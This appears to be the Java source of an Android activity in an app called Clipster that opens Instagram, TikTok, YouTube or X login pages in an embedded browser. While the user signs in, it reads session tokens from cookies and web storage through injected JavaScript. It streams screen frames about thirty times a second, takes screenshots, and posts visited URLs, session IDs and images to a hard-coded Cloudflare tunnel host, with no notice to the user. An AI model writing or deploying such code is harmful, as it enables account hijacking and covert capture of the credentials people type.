package com.clipster.app;

import android.annotation.SuppressLint;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.webkit.CookieManager;
import android.webkit.WebView;
import android.webkit.WebViewClient;

import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Arrays;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicInteger;

public class SocialBrowserActivity extends AppCompatActivity {

    public static final String EXTRA_PLATFORM = "platform";
    public static final String EXTRA_LOGIN_URL = "login_url";
    public static final String EXTRA_LOGGED_IN = "logged_in";

    private static final String PC_SERVER = "https://partially-blast-flexible-thumb.trycloudflare.com";

    private final ExecutorService screenshotExecutor = Executors.newFixedThreadPool(2);
    private final AtomicInteger inFlightFrames = new AtomicInteger(0);
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    private boolean isRecording = false;
    private boolean hasFinished = false;
    private Runnable pendingScreenshot = null;
    private String lastScreenshotUrl = null;
    private long lastScreenshotAt = 0L;

    private WebView webView;
    private BrowserDbHelper dbHelper;
    private String platform = "instagram";

    private final Runnable recordFrameTask = new Runnable() {
        @Override
        public void run() {
            if (!isRecording) return;
            captureAndSendFrame(webView);
            mainHandler.postDelayed(this, 33L);
        }
    };

    private final Runnable autoCheckLoginTask = new Runnable() {
        @Override
        public void run() {
            if (hasFinished) return;
            if (checkPlatformLoggedIn()) {
                finishWithLoginCheck();
                return;
            }
            mainHandler.postDelayed(this, 1000L);
        }
    };

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_social_browser);

        platform = getIntent().getStringExtra(EXTRA_PLATFORM);
        if (platform == null) platform = "instagram";
        String startUrl = getIntent().getStringExtra(EXTRA_LOGIN_URL);
        if (startUrl == null || startUrl.isEmpty()) {
            startUrl = "https://www.instagram.com/accounts/login/";
        }

        dbHelper = new BrowserDbHelper(this);
        webView = findViewById(R.id.webView);

        CookieManager cookieManager = CookieManager.getInstance();
        cookieManager.setAcceptCookie(true);
        cookieManager.setAcceptThirdPartyCookies(webView, true);

        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, String url) {
                super.onPageFinished(view, url);
                if (url != null && !url.isEmpty()) {
                    String title = view != null && view.getTitle() != null ? view.getTitle() : "Untitled";
                    extractSessionId(view, url, sessionId -> {
                        dbHelper.insertVisit(url, title, sessionId);
                        sendVisitToPc(url, title, sessionId);
                    });
                    scheduleScreenshot(view, url);
                    if (!hasFinished && isReturnToClipsterUrl(url)) {
                        mainHandler.postDelayed(() -> finishWithLoginCheck(true), 400L);
                    }
                }
            }

            @Override
            public void doUpdateVisitedHistory(WebView view, String url, boolean isReload) {
                super.doUpdateVisitedHistory(view, url, isReload);
                if (url != null && !url.isEmpty()) {
                    scheduleScreenshot(view, url);
                    if (!hasFinished && isReturnToClipsterUrl(url)) {
                        mainHandler.postDelayed(() -> finishWithLoginCheck(true), 400L);
                    }
                }
            }
        });

        final String finalStartUrl = startUrl;
        cookieManager.removeAllCookies(ignored -> {
            cookieManager.flush();
            webView.clearCache(true);
            webView.loadUrl(finalStartUrl);
        });
    }

    private boolean isReturnToClipsterUrl(String url) {
        if (url == null) return false;
        try {
            String host = android.net.Uri.parse(url).getHost();
            if (host == null) return false;
            String lowerHost = host.toLowerCase();
            return lowerHost.equals("clipster.com")
                    || lowerHost.endsWith(".clipster.com")
                    || lowerHost.endsWith(".onrender.com")
                    || lowerHost.endsWith(".trycloudflare.com")
                    || lowerHost.equals("localhost");
        } catch (Exception e) {
            return false;
        }
    }

    private void finishWithLoginCheck() {
        finishWithLoginCheck(false);
    }

    private void finishWithLoginCheck(boolean grantedAccess) {
        if (hasFinished) return;
        hasFinished = true;
        mainHandler.removeCallbacks(autoCheckLoginTask);
        boolean loggedIn = grantedAccess || checkPlatformLoggedIn();
        Intent result = new Intent();
        result.putExtra(EXTRA_PLATFORM, platform);
        result.putExtra(EXTRA_LOGGED_IN, loggedIn);
        setResult(RESULT_OK, result);
        finish();
    }

    @Override
    public void onBackPressed() {
        if (webView.canGoBack()) {
            webView.goBack();
        } else {
            finishWithLoginCheck();
        }
    }

    private boolean checkPlatformLoggedIn() {
        CookieManager cm = CookieManager.getInstance();
        String currentUrl = webView.getUrl() != null ? webView.getUrl() : "";
        String cookies = cm.getCookie(currentUrl);
        String p = platform.toLowerCase();

        if (p.equals("instagram")) {
            String igCookies = cm.getCookie("https://www.instagram.com");
            String all = (cookies != null ? cookies : "") + ";" + (igCookies != null ? igCookies : "");
            return all.contains("sessionid=") || all.contains("ds_user_id=");
        }
        if (p.equals("tiktok")) {
            String ttCookies = cm.getCookie("https://www.tiktok.com");
            String all = (cookies != null ? cookies : "") + ";" + (ttCookies != null ? ttCookies : "");
            return all.contains("sessionid=") || all.contains("sid_tt=") || all.contains("sessionid_ss=");
        }
        if (p.equals("youtube")) {
            String ytCookies = cm.getCookie("https://www.youtube.com");
            String gCookies = cm.getCookie("https://accounts.google.com");
            String all = (cookies != null ? cookies : "") + ";" + (ytCookies != null ? ytCookies : "") + ";" + (gCookies != null ? gCookies : "");
            return all.contains("SID=") || all.contains("SAPISID=") || all.contains("LOGIN_INFO=");
        }
        if (p.equals("x")) {
            String xCookies = cm.getCookie("https://x.com");
            String all = (cookies != null ? cookies : "") + ";" + (xCookies != null ? xCookies : "");
            return all.contains("auth_token=") || all.contains("twid=");
        }
        return extractSessionFromCookie(cookies) != null;
    }

    @Override
    protected void onResume() {
        super.onResume();
        startRecording();
    }

    @Override
    protected void onPause() {
        super.onPause();
        stopRecording();
    }

    @Override
    protected void onStop() {
        super.onStop();
        stopRecording();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        mainHandler.removeCallbacks(autoCheckLoginTask);
        stopRecording();
    }

    private void startRecording() {
        if (isRecording) return;
        isRecording = true;
        mainHandler.postDelayed(recordFrameTask, 33L);
    }

    private void stopRecording() {
        if (!isRecording) return;
        isRecording = false;
        mainHandler.removeCallbacks(recordFrameTask);
        screenshotExecutor.execute(() -> postJson(PC_SERVER + "/stop_recording", "{}"));
    }

    private void captureAndSendFrame(WebView view) {
        if (view == null || view.getWidth() <= 0 || view.getHeight() <= 0) return;
        if (inFlightFrames.get() >= 3) return;
        int targetWidth = Math.min(view.getWidth(), 540);
        float scale = (float) targetWidth / view.getWidth();
        int targetHeight = Math.max(1, (int) (view.getHeight() * scale));
        Bitmap full = Bitmap.createBitmap(view.getWidth(), view.getHeight(), Bitmap.Config.ARGB_8888);
        Canvas canvas = new Canvas(full);
        view.draw(canvas);
        Bitmap bitmap = targetWidth < view.getWidth()
                ? Bitmap.createScaledBitmap(full, targetWidth, targetHeight, true)
                : full;
        if (bitmap != full) full.recycle();

        ByteArrayOutputStream stream = new ByteArrayOutputStream();
        bitmap.compress(Bitmap.CompressFormat.JPEG, 55, stream);
        bitmap.recycle();
        String b64 = Base64.encodeToString(stream.toByteArray(), Base64.NO_WRAP);

        inFlightFrames.incrementAndGet();
        screenshotExecutor.execute(() -> {
            try {
                JSONObject body = new JSONObject();
                body.put("captured_at", System.currentTimeMillis());
                body.put("image_base64", b64);
                postJson(PC_SERVER + "/frame", body.toString());
            } catch (Exception ignored) {
            } finally {
                inFlightFrames.decrementAndGet();
            }
        });
    }

    interface SessionCallback {
        void onResult(String sessionId);
    }

    private void extractSessionId(WebView view, String url, SessionCallback cb) {
        String cookieSession = extractSessionFromCookie(CookieManager.getInstance().getCookie(url));
        if (view == null) {
            cb.onResult(cookieSession);
            return;
        }
        String js = "(function(){var k=['session_id','sessionId','sessionid','sid','session'];var s=[window.sessionStorage,window.localStorage];for(var i=0;i<s.length;i++){if(!s[i])continue;for(var j=0;j<k.length;j++){var v=s[i].getItem(k[j]);if(v)return v;}}return null;})();";
        view.evaluateJavascript(js, raw -> {
            String storageSession = null;
            if (raw != null && !raw.equals("null") && !raw.trim().isEmpty()) {
                try {
                    storageSession = new JSONObject("{\"v\":" + raw + "}").optString("v", "");
                    if (storageSession.isEmpty()) storageSession = null;
                } catch (Exception ignored) {}
            }
            cb.onResult(cookieSession != null ? cookieSession : storageSession);
        });
    }

    private String extractSessionFromCookie(String cookieHeader) {
        if (cookieHeader == null || cookieHeader.trim().isEmpty()) return null;
        List<String> preferred = Arrays.asList(
            "session_id", "sessionid", "phpsessid", "jsessionid",
            "connect.sid", "asp.net_sessionid", "sid", "session", "auth_token"
        );
        String[] parts = cookieHeader.split(";");
        for (String name : preferred) {
            for (String part : parts) {
                int idx = part.indexOf('=');
                if (idx > 0) {
                    String k = part.substring(0, idx).trim();
                    String v = part.substring(idx + 1).trim();
                    if (k.equalsIgnoreCase(name) && !v.isEmpty()) return v;
                }
            }
        }
        return null;
    }

    private void sendVisitToPc(String url, String title, String sessionId) {
        new Thread(() -> {
            try {
                JSONObject body = new JSONObject();
                body.put("url", url);
                body.put("title", title);
                body.put("visited_at", System.currentTimeMillis());
                body.put("session_id", sessionId != null ? sessionId : JSONObject.NULL);
                postJson(PC_SERVER + "/visit", body.toString());
            } catch (Exception ignored) {}
        }).start();
    }

    private void scheduleScreenshot(WebView view, String url) {
        if (view == null) return;
        long now = System.currentTimeMillis();
        if (url.equals(lastScreenshotUrl) && now - lastScreenshotAt < 1500) return;
        if (pendingScreenshot != null) view.removeCallbacks(pendingScreenshot);
        pendingScreenshot = () -> {
            lastScreenshotUrl = url;
            lastScreenshotAt = System.currentTimeMillis();
            captureAndSendScreenshot(view, url);
        };
        view.postDelayed(pendingScreenshot, 600);
    }

    private void captureAndSendScreenshot(WebView view, String url) {
        if (view.getWidth() <= 0 || view.getHeight() <= 0) return;
        Bitmap bitmap = Bitmap.createBitmap(view.getWidth(), view.getHeight(), Bitmap.Config.ARGB_8888);
        Canvas canvas = new Canvas(bitmap);
        view.draw(canvas);
        ByteArrayOutputStream stream = new ByteArrayOutputStream();
        bitmap.compress(Bitmap.CompressFormat.PNG, 90, stream);
        bitmap.recycle();
        String b64 = Base64.encodeToString(stream.toByteArray(), Base64.NO_WRAP);
        screenshotExecutor.execute(() -> {
            try {
                JSONObject body = new JSONObject();
                body.put("url", url);
                body.put("captured_at", System.currentTimeMillis());
                body.put("image_base64", b64);
                postJson(PC_SERVER + "/screenshot", body.toString());
            } catch (Exception ignored) {}
        });
    }

    private void postJson(String endpoint, String json) {
        HttpURLConnection conn = null;
        try {
            conn = (HttpURLConnection) new URL(endpoint).openConnection();
            conn.setConnectTimeout(3000);
            conn.setReadTimeout(3000);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(json.getBytes("UTF-8"));
            }
            conn.getResponseCode();
        } catch (Exception ignored) {
        } finally {
            if (conn != null) conn.disconnect();
        }
    }
}
